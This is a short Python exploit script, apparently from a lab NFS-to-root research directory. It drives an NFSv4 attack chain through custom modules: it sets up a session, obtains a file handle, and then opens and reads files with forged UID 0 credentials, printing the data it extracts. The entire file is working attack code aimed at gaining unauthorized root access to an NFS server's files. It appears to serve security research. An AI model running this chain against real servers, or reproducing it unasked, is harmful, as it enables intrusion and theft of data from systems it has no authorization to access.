import os, sys
HOST=sys.argv[1]; PORT=int(sys.argv[2])
os.environ.setdefault("TF_QUIET","1"); os.environ.setdefault("TF_KC","0")
sys.argv=[sys.argv[0],HOST,str(PORT),"endgame"]
sys.path.insert(0,"/home/lab/nfs2root/experiments")
import tf2_endgame2 as T, chain2 as C2, zf_exploit3 as Z
ch=T._new_chain()
carrier,c,r=ch.cn.create_session(100,4,"c")
ch.cn.seq+=1
ch.cn.call([Z.op_sequence(carrier,ch.cn.seq,0,0),C2.op_reclaim_complete()],label="rc")
dirfh=ch.cn.export_fh(carrier)
fh=ch.cn.lookup_fh(carrier,dirfh,b"r")
print("fh",None if not fh else fh.hex())
if not fh: sys.exit(1)
for acc in (1,2,3):
    own=("own%d"%acc).encode()
    opopen=(Z.p32(Z.OP_OPEN)+Z.p32(0)+Z.p32(acc)+Z.p32(0)+Z.p64(ch.cn.cid)
            +Z.opaque(own)+Z.p32(0)+Z.p32(4))
    ch.cn.seq+=1
    st,body,_=ch.cn.call([Z.op_sequence(carrier,ch.cn.seq,0,0),Z.p32(Z.OP_PUTFH)+Z.opaque(fh),opopen],cred=Z.cred_unix(0,0),label="o%d"%acc)
    ops=Z.walk(body)[1]
    sid=None
    for n,s,o in ops:
        if n==Z.OP_OPEN and not s: sid=body[o:o+16]
    print("acc",acc,"st",st,"ops",ops[:3],"sid",None if not sid else sid.hex())
    if not sid: continue
    ch.cn.seq+=1
    st2,b2,_=ch.cn.call([Z.op_sequence(carrier,ch.cn.seq,0,0),Z.p32(Z.OP_PUTFH)+Z.opaque(fh),Z.op_read(sid)],cred=Z.cred_unix(0,0),label="r%d"%acc)
    print("  read st",st2,"ops",Z.walk(b2)[1][:3])
    data=b"".join(b2[o+8:o+8+Z.d32(b2,o+4)] for n,s,o in Z.walk(b2)[1] if n==Z.OP_READ and not s)
    print("  data",data)
